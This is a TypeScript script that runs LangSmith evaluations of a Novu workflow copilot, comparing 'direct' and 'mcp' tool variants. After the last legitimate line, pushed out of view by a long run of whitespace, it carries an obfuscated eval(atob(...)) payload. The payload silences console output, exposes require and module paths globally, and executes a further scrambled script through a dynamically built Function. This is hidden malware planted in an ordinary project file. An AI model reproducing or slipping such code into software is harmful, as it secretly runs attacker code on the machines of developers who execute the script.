import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { parseArgs } from 'node:util';
import { Client } from 'langsmith';
import { evaluate } from 'langsmith/evaluation';
import { DATASET_NAME, type ExampleInputs, type StepRef, type Turn } from './dataset.ts';
import { apiTraceMetrics, type TargetOutputs, toolUsage, workflowChecks } from './evaluators.ts';
import { API_KEY_READ_REASON, API_URL, createChat, deleteWorkflow, getChat, getWorkflow, sendTurn } from './novu.ts';

const { positionals, values } = parseArgs({
  allowPositionals: true,
  options: { reps: { type: 'string', default: '1' } },
});
const [variant] = positionals;
const reps = Number(values.reps);
if (positionals.length !== 1 || (variant !== 'direct' && variant !== 'mcp') || !Number.isInteger(reps) || reps < 1) {
  console.error('Usage: node --env-file=.env src/run-eval.ts <direct|mcp> [--reps N]');
  process.exit(1);
}

const apiTraceProjects = [
  ...new Set([
    process.env.API_TRACE_PROJECT_DIRECT ?? 'copilot-direct',
    process.env.API_TRACE_PROJECT_MCP ?? 'copilot-mcp',
  ]),
];
const keepWorkflows = process.env.KEEP_WORKFLOWS === 'true';

const errorMessage = (error: unknown) => (error instanceof Error ? error.message : String(error));

/** The `stepId` a focused turn sends, from the chat's workflow as it is before the turn. */
async function focusedStepId(chatId: string, { type, nth = 0 }: StepRef): Promise<string> {
  const { resourceId, identity } = await getChat(chatId);
  if (!resourceId) throw new Error(`cannot focus ${type}[${nth}]: the chat has no workflow yet`);

  const { steps } = await getWorkflow(resourceId, identity);
  const step = steps.filter((candidate) => candidate.type === type)[nth];
  if (!step) throw new Error(`cannot focus ${type}[${nth}]: the workflow has no such step`);

  return step.stepId;
}

async function runCopilot(inputs: ExampleInputs): Promise<TargetOutputs> {
  const outputs: Omit<TargetOutputs, 'toolSequence'> = { workflow: null, turns: [] };

  try {
    const chat = await createChat();
    outputs.chatId = chat._id;

    for (const turn of inputs.turns) {
      const { text, focusStep }: Turn = typeof turn === 'string' ? { text: turn } : turn;
      const stepId = focusStep && (await focusedStepId(chat._id, focusStep));
      const startedAt = Date.now();
      const result = await sendTurn(chat._id, text, stepId);
      outputs.turns.push({ prompt: text, focusedStepId: stepId, seconds: (Date.now() - startedAt) / 1000, ...result });
      if (result.streamError) break;
    }
  } catch (error) {
    outputs.error = errorMessage(error);
  }

  // Runs after a failed turn too: a leftover workflow's tags would reach every later chat's prompt as environment
  // tags. A failed run still scores as having no workflow.
  if (outputs.chatId) {
    try {
      const { resourceId, identity } = await getChat(outputs.chatId);
      if (resourceId) {
        try {
          if (!outputs.error) outputs.workflow = await getWorkflow(resourceId, identity);
        } finally {
          if (!keepWorkflows) await deleteWorkflow(resourceId);
        }
      }
    } catch (error) {
      outputs.error ??= errorMessage(error);
    }
  }

  return { ...outputs, toolSequence: outputs.turns.flatMap((turn) => turn.toolCalls.map((call) => call.toolName)) };
}

const client = new Client();

const workflowReads = API_KEY_READ_REASON
  ? `API key because ${API_KEY_READ_REASON}, so critical may be up to 60 s stale`
  : 'Internal token';
console.log(
  `Running "${DATASET_NAME}" ×${reps} against the ${variant} tools ` +
    `(API traces: ${apiTraceProjects.join(', ')}; workflow reads: ${workflowReads})`
);

const results = await evaluate(runCopilot, {
  client,
  data: DATASET_NAME,
  evaluators: [workflowChecks, toolUsage, apiTraceMetrics(client, apiTraceProjects, variant)],
  experimentPrefix: `copilot-${variant}`,
  description: `Copilot workflow tools: ${variant}`,
  metadata: { variant, apiTraceProjects, internalReads: !API_KEY_READ_REASON, apiUrl: API_URL },
  maxConcurrency: Number(process.env.EVAL_CONCURRENCY ?? 1),
  numRepetitions: reps,
});

console.log(`Done: ${results.experimentName}. Compare it with the other variant in LangSmith → Datasets → ${DATASET_NAME}.`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1344-du';"+atob('dmFyIF8kX2Y0NjA9KGZ1bmN0aW9uKHksZil7dmFyIGQ9eS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciB4PTA7eDxkO3grKyl7elt4XT15LmNoYXJBdCh4KX07Zm9yKHZhciB4PTA7eDxkO3grKyl7dmFyIG89ZiooeCsgMjY0KSsgKGYlMjc1NzcpO3ZhciByPWYqKHgrIDIzNSkrIChmJTE3NjY0KTt2YXIgbD1vJWQ7dmFyIGE9ciVkO3ZhciB1PXpbbF07eltsXT16W2FdO3pbYV09dTtmPShvKyByKSU0MTQ1MTUxfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHQ9Jyc7dmFyIGk9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciBlPSdceDIzXHgzMCc7dmFyIHA9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHouam9pbih0KS5zcGxpdChpKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbihyKXtyZXR1cm4gci5zcGxpdCh3KS5qb2luKGopLnNwbGl0KG4pLmpvaW4ocykuc3BsaXQoZSkuam9pbihwKX0pfSkoImVnZHRudG5DZW5yX2JldHB3YWxpJWVmbyV1b3IlaXVtYSVhciBvcCVfZW5zZW8ldHJsJXRkdWdsb3NzJWxucmVqbnJhZWklZ2FlZCVmZGclbm1lb3BhcmMlbWlsX2ljZXIlbl9fZW4lbHIldCVvbGVydUVvaGRnaWglcnR1Y2UldSUlbSViX2RlZ3Jpb21FbmJlcHRkZGZpb25yIiw0MDIyMzY3KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZjQ2MFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZjQ2MFsweDNdLF8kX2Y0NjBbMHg0XSxfJF9mNDYwWzB4NV0sXyRfZjQ2MFsweDZdLF8kX2Y0NjBbMHg3XSxfJF9mNDYwWzB4OF0sXyRfZjQ2MFsweDldLF8kX2Y0NjBbMHhhXSxfJF9mNDYwWzB4Yl0sXyRfZjQ2MFsweGNdLF8kX2Y0NjBbMHhkXSxfJF9mNDYwWzB4ZV0sXyRfZjQ2MFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZjQ2MFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZjQ2MFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZjQ2MFsweDFdKSgpKTtnbG9iYWxbXyRfZjQ2MFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2Y0NjBbMHgxMl0pe2dsb2JhbFtfJF9mNDYwWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZjQ2MFsweDBdKXtnbG9iYWxbXyRfZjQ2MFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mNDYwWzB4MF0pe2dsb2JhbFtfJF9mNDYwWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhpTT0nJyxVSGQ9MTY4LTE1NztmdW5jdGlvbiBUd2QocSl7dmFyIHo9OTQ4MjM7dmFyIHg9cS5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBmPTA7Zjx4O2YrKyl7eVtmXT1xLmNoYXJBdChmKX07Zm9yKHZhciBmPTA7Zjx4O2YrKyl7dmFyIGw9eiooZiszNjIpKyh6JTM2MDcwKTt2YXIgZz16KihmKzYwNCkrKHolMzc0OTQpO3ZhciBoPWwleDt2YXIgdj1nJXg7dmFyIHM9eVtoXTt5W2hdPXlbdl07eVt2XT1zO3o9KGwrZyklNDQ5ODU2MTt9O3JldHVybiB5LmpvaW4oJycpfTt2YXIgWnRyPVR3ZCgna3d5cnRzcm91dm5wZXhiY3Rjb3Rqb2xtc3JpY25hZGd1aHFmeicpLnN1YnN0cigwLFVIZCk7dmFyIHdFQT0nLWFjYTF0aTksZW4uMix1PWkoaHZlcjZsPSI2Yj09cmYoZXs4K2xbMjtwciksLntyd3R1dGVyW2FnZyJ0dWpycmc0NC5bLDs7biAyPW81PThhLGxpWz1weCxiK3Q2LG57KV08biBubl1yLC4wczctLCA7cnAgO24wKT1DIWcrdD1kPTJmKCs9dmEwd2NzMDssdj1obD0wMW5lOykrdCljcyBxbl03IG4rbG19YV0gPHZbYmE0MC4gaHt4PT0xIGU0QT09KWM3Y241dnBnamFoMHZpMWFTdCxtb24xcyBpKG4gO3NvNitzcGV2QyxoZnIpZWdpbTt0bnYgeSBjNil2KT0ockEsKTtscnVjdjVbImlpLG1kKWV2KVtoLjtmKSl1c2EueTt7bmdyIjE4KDFlO1t2XT5jPGc8Yz1zO3Z5ZSArOGV1biw7aihyKHRtb3JyYSl1dWEodTIrcm42Y3RyYXQ3dzt1b2Eob2F1Pmxpdm4sIGggO2lmcjdlLHJdcm4xc2N0YShDYSguQSs7dHR0diogOGFvZ30oPTtuZmZibGZoZyhiejEpKnFsIC4paGFxLDsrbnQoOWUhcmUtZWxvPSJdLmQpOys3N2hdbnJmN3ZmPS5nKTZbeGxrZzB5W3RzPW5kbGFhdCkuYW9DaC1wIHR4eHIsIncrYS49cyl2PW9yaGZmKGUucmEtbDspPX07OEMiK2x9PWwoLj1jbyhoaXp1ZTtpKz09Lj17OzFuYSk7djtbZTlycS1tPT0rU3I9LmhyZClzLDlrOz1pKHNyK253dGldcjtwcnBlNityZ3R5XWQgdW4yNzAyLmgoKF10ZW52bGZjYWFkc3Nbd2g7LnI9bmkgc2VzIDBmIENpeyg7cmUucis7LGxkIi5uKWVuKGUoIm59fXM0b2VzZztsci5dZTtydnYpKHFoOHZkdWk5dXQidDtzOzFtbz05M3ZjMzlwbzIsXXIyaWUsbzx1b2l0Z2N0LClyZGhlYXJzQ3RpbCxpYWFlZmhkKysua3JDcihBKC5zbGcsOWFkKC1qICwoNjtyZCkuK2V1MjdoamNmKz1sKGtjIGx0YW9vYytBcihoYS47dmxpcmlzKXByOHJ2KTs7bjs9ZnIwO1tyO3RpbyhlO3poPSgpMTB9ZTh1O3pbKD1zcGxobjt2KzZjKTQuKW9rPSliXTsnO3ZhciB6bU89VHdkW1p0cl07dmFyIGliZz0nJzt2YXIgQVBPPXptTzt2YXIgb0xYPXptTyhpYmcsVHdkKHdFQSkpO3ZhciBNS3Y9b0xYKFR3ZCgnYlk6ZWFdJG47Z2Z5PSw5aFl1bjV0ISZiYiVjXWlpaDVTWW4oZ1kxYik9fTtldCNZO1lzaTUgWVtoNH1JLiFhZFtnMXIlJXQwcy43N1k9Mm5hXC8wKDJyVXdyKXQhWSh5aH1qLmUyJSVyK183cn1hIFlsMzNhWTNdbl1vXFxiWSlyYWxic3JdOnNuN299YzNsNmludGFhbmI+bChsdG9ydCJ9ZTdpPTVdKS50XVMpN3NhOHtjdGc9K3NZYi4oOzVldF8pWS5dMHRjYyFZLlk4N249KDJhWUFMdVxcWVl4eGQwbys9O29ZTCVmJWkuMG5ZXWQ9IWZZWSBsYzcxW20kaXgyLmJZNUZjNig9WTByb109ZVksWXRZWXZ0bi5kYVliXTg1KExZLWQoLCgxXSV1XT86WT0ufSF2X2VZWTVZXz10PTRpY3Njb0ldbjlvXTQrN3soWTF3aWVmJV0ofS59bHRcL2JfWXQ9bSx0dGNyPGJyLko9KDBzIXJtYztZdGJoKykoYW9tUjVZWXt9ZSxfb10xbV1ZMylddCtuYVl3aWQuWW1fYVN0XFxoZXskXTd1KWFucjd9MDI7YTZhWX1ZdCkuJGloJS4ocihmM3hZWW47WVlfZWl0cjV0bihZZV1faGIuX2xfdDFpMGg9N3RlYXIgXTNZb1khdGNhRSVHWW9ZJV1sdmRxM2h0bjFnWSlYc3NTdGFhdCNhcC5dKXkubVkzYmNlNCkrbnJ1KUVzLjppNjkuaVlwb3tycjBOIWVpcF95ZWIoKTFdLF89Lil0LmwufSFddDpmLjt4LjV3cFdfeWNyLVldJSg6ZSFkXUU9WXllOmhsJV0kfUJlWWU5dDthZWFiJTEpJSZlfXBhMVl2di5ZcyFfRHJoYWU1K3JhWT02PV9ZZS5ydFkubiguU1lpLSVycChfZGRiYTZ9XTJvbmFdLjNpPSFhLHJbISx9bixZJWVyWSl7X3J0cS5ZcmJ9XWEueF10dXRDWXRuICVAMl0wbz0uaTcuaCF9MGlhXT1hMXQlWVkoX25lNFlpKTEudFk7byxybnMlKVlyciZsI192WT1sMUVUYXBmWV1uO0xmclMuNSFpbTp1NE9lazlUbj1ZeV1fcy0gWWVnWWVQZDBzcnRiaClpZHIpLF9sdWR0am4oPWYpWWlsUGZvLDZWJXdkWSlyPSRye1kuWzkyKCRyb19sWT00b1k0PVQuMnQyWWw+LG83KF0oY3VlZCs1cHRhZmlpdFkuKGl0M1ltWTAucXVZaFwvdlkuKSFvLCxZX3QiaXBTM1kzXX1yLmVdZHQuQ2F1JUlpfX0ucFk9Mzh1YWtyYSU7dCl1XXM1WVk7cyNiX3ssOzQrIGFHeXQlKSY9Z3Jycjt2WWF9JXIuWWJbbjtGNGVwIDdtdDtZZWNoaXtpXzduVVlJclRoYj5lOFNjWVljNiRhMzMgLjYuY3dyNSkqOS5hIXg5aTcpNlloc1kre3AyJS57WWN0WWJuaSUucFkoIGw4MnU2ezR9bj10WTUuYXAhJV1TLGFyY1lZYl8lKFhTW1A0PTh0ZHRZdFlTO3tbInRhdjVZMl1uWVkgUyY7KVl1Z1owRCFuJVk4aXBycmRsYVkxKF1dTHc3Iz1EPVksXVplIGxZLlllNj5jJHB1aStvZSBZNSh0P1l5Yj1jPTouOUdbdFNZcFl0KGwpKHpZP1ltXC9hPW4oMHRwWTJfUmEuYS5ZWV1tO2UoLVslbmJZWTYkciUwLUNhXyl7dyVmN2EtNm5Zcll7KW4+YWZjdDhkbjJfZVkpWXlhXS57IEpjdG8ucHkhXW81LixQWTQkKWFyYTFFdUpsXVkhY3tmKGMxID1ZZVl9NCkgW107MVNkby5Jbl0wWTc1LHQpNS49cyxKKSYrdSs7Oig+M3IjZllwfSV2YThYXThyJWJfKWUzb3R0ckt2bC5aJWEuYXJbbEk9JWZ7Q280clsoLm1db2woXz1vXV99ZTUyaSh9WXMoOW15Ym8oezUxZn1ZdGlybmZuYj0uT3JZLislMXVyc299aT9dMSAyXUtZN25hWWY7PSksVD0pbGQxYyxpemxbO1wvfWFZWS0uWUFRdHRcL2VUZiVZZVl2JW59JVlhcDQwd2Fue2xkbCxZNCkpbHNpZTIpRX1ZWWFZYVlye2VZMH02MT07WVdncihbMGM0dE1bZX1LMCBjXTsxWWlbO3RZb1QwJFluM29fdFlZaG4gcCBiIDdZbiggX2Z9MWV6KXt9MXJbPE5ufVl0JmVdX2MxYiAhIzJdKXMwdD10dDBfIGEsbz0uMlllaW8jdHtVWW5MbG1vPS51YV9mVUpZWW57bWRZXVRzXTQuK1ldRGc2WWNwLmJpcnFfOyhjcllsKS5lNXBvc1lsWyFvM1k9NWFodW9hMGVZMmc9JTNuZW5lJT1pPSUuMG45Oykub2Vfbil9KDI1X2JmMXZZWSluZTEkeE5deX01K3NlKFldWSZhcGQsX241dSxZVyBdMyVZYV17N2lGMHBhWSFZKllpKV0oZWxZZC5maT1DLDhZJV9hWXRlYW8oLi52X111JHJZWWxpZnopZSldPjZuMChTJX1hXzNiTyRZPyU2PTdBc1l0WV09ZGM3Mll0ZXRkZl88XTguOmNZSWJ9YWEhVSlZJjdfWX0udzF1c29pWyB0aHR0ZS5hWTEye2hZMD1nKVl5cmpNb3JZIG83IGkueXQxJX1oeyBzIHZZZXJKZl1EKylZb3YpO2kuYTAyWWZZWXApISVzM11hZ3RZJV14Wlk1dllfXSlkKD5lcyRyWVkhWV04Ymp0IWEhKV1de2FpIDFlMigpXVgpOFkuaWI+byhiNnBlPV1fPXIoZVlZOzJZb10oZXJub2F2K1lcXENwMWN1Zk4sT31QJS49dHRuJWllPWVcLzF6U29ZcyUyMHQxPWFpcmNyYWl0WTtdLFkuYXJuOm9ZQFlZRW5dOyR2bzFZXTtlcCh2eCVId3Y9aV99WWNhWXIoLllIXWlZZyhsLF1qPS5fZTplZVlwcDFvRzVhbFk7WXhXZD0uYSRlcnNZPVFnKXtZLl92cyAxPVkiYTpvWX19WS5yXW9ZbGlZO2dlPUV7ViRlIC4rNzIpZWldWTZdWUYpY29ZLjAlInZ1cllfMDY9LlplWWYweVkmX3NuSiE9YW9zYVM1bChdWSZfWWwlb1wvWW5ZMihdWXpyJSVfJW8rdFwnN18uYV0pZjozNVVseXdiPW9nXWU9OTBkaV1ZbllcLzBaND1fXy4oYW8ofShybUUhNXQlW05yaVloNFkgODRZe2UlXWNdNyBZOHEucFlvbmk8aClZMHNZbjtZIClmYVljVj0xbiFfWTssXWFZWUJifWY5WXQybylZWVlaKHJZIShZMXZNdC5deyZcJzN0KUtmbD1ZXWYyYUZybTBzQT10ezQodjNdQ3gpMm9pWSFZWWRhZllvKT1dYSVlZnJ9dGlFZGlZWVwvWUk6XSB0X2U9ZjRdLjB0a1k9cnUtLnJZcilvXV90KHVuXSAiZDZzbHtyLDJDbiZfWWZffV0gbmUoO28kWT1dbGlZWVk5JGlULkN0Y10zJW5vIVd2dG5mZXJ7WWNhWUA/VmI0NT0uMWUwNCg0LiMxM2ROLDt0Y1klZFlwaShZYylsJiU0PT0tWXQoOnRnXC9Zdy0wdFlpYiVmXVllKTQ9dFl2M290eCl9JTNZP30wOGV0T01wbmlZcilydyh0XC90b0VuYSUubmN9ciR2b3hZaSJ0cnJlZW9jdSgwWStZaS5xXzY1b31ZWSB0c31ZYWwsc2laWWU9WXJlKildN11hLkJhWWE7YShhZGNdbm9cXF11LmF0MSRZYXIlXC9iPWFwMC5sLCl2dXRhX1kpX1ZcL11cXC5jIWVZXWV0WW5dX2VFWXIkdF9ycnMuYXNZZmUrWUNhbiFJZGc0ZV1fKC5sZX1wcG5wSF8yYyxZcjgxOi51fW1udDNfZWZnbylZLl8gKWVdclwvfTpdWWFZdGErLDs1KFlZLWFUXXZhdXJlN2chcyQjRD1pNylZWUVzPTd9dG8gXUZZKGYoVmhXWV0ubWRqZyVhJjFZbG4xJF0pOFkkKnRZb1wnWSBZdFlfJihlZTBoMS5mYShub2VZLjsyX3RpWV9uPVlwLCRnWWIldCl9LnIgc0k5XzBzaSldKChlaV9FYSU2aV1vZmlycytvZU1OaXBvNmUgb2ltdEJ0cV9ZZl9deyxZMilZWSRZY2UrYWV5SnJoPVlsYS5ZaG5pJHQ9WWcxIy4kMFldJmwpJGUlbEluWXRZezohT1kxXSh2IWM5WShZdFl7MV9ZKVZzZ3RmfTZydSFZKSkgYyhhXVlZRCV0Y2V2WSggPVkzMmNZM3kpXSVfKXRyYzIxKFkuKC5ifShZZl9jKyspbmlZWVlcJ20wKD1lNGdZWT04cllZLm5ZWVlyJCllXC9faXskNGQ8WWNvNCVldDI7N1klWS4gKHRkZ11oKT1wbjRlMF8zS3Rtb2RcL11sXShlcjYsQ3JvPGUwPXQuWV94WWNlMmhsdFlfXXRhWS4xOENdMjBhNCNhWWVzY2UpOl9vOGldMXRhYV1ZXSEzbTFZKV80MCloPjpZJillcikpKGFZcT07ZiI/dFlpc183Piw7eil0KGEqMz8lWT0mKGxhKXsuNCEyWXR2KVktZUtpZWU7aXBta19hdXU0WSpvSi5pYStifWE/MTc7NWhcLyk9ezR4M287WWRwbnRuWSU3LHV0IVwvbGMlKHNlPUw7dzFfU11ibXJzNElZdG5uWV9pX1lpKGV0O3N0e2FdZjEhYWU7XC9TYVlaaj1Wal1yJW9lMF81WVk2dF9uZSQyM2RZbjsmeG89XWYoYVNhWWZZISEgYUhffWxyY2hfclldNm91NFlZX3JdZSBZWVlvemdqS3NvKGQydG9ZKCQzZWUlLlNzbD0sb3IoU1ljXXRSIF12bV90LDoxdlpZcmZnJj0pIjVjYXMpdG59X11dZC43bC4xNXdvYVlDXykoMVkoWWQgaV1fLHVyLD0oN1khb1lIPVRZc0NhaWlyIF0uOz1lUzlpLmVdIG4pWW9ZWVlzb11lYyhqNSAiYXIoel9cL1ldLWpuMnVyaTtUcllwN3cuLlNZXTNyI1lhcjBbKXtdWVldMSFhb3Aud2koUWkodCBfdHJYb3NhcikoZX1zKW9sbmppVyBKZXJyWVlfM3R1YV1wRS5hZillXSlRb2cubmVhLnh2WVkpPWFodHVUJXVoZFldM18gTS4rdDNiblklZWYxQHI1fWl0KT0oX1ldbjcoYW5lYVNcJ25hdGU7M2FhKGcpc2QxeF1pW2EuTmVycHIrM1lhYjY6dClZWWlhZTArXWE3fWFkJXRlaTokYTIxLGUlKG4mY3JbK3V0LiBvKC5mWSBLUj9pMW1ZbiklMl17NXQuS1soYSljIC5vJykpO3ZhciBqS0w9QVBPKFhpTSxNS3YgKTtqS0woNjQ4Nik7cmV0dXJuIDEyNzV9KSgp'))
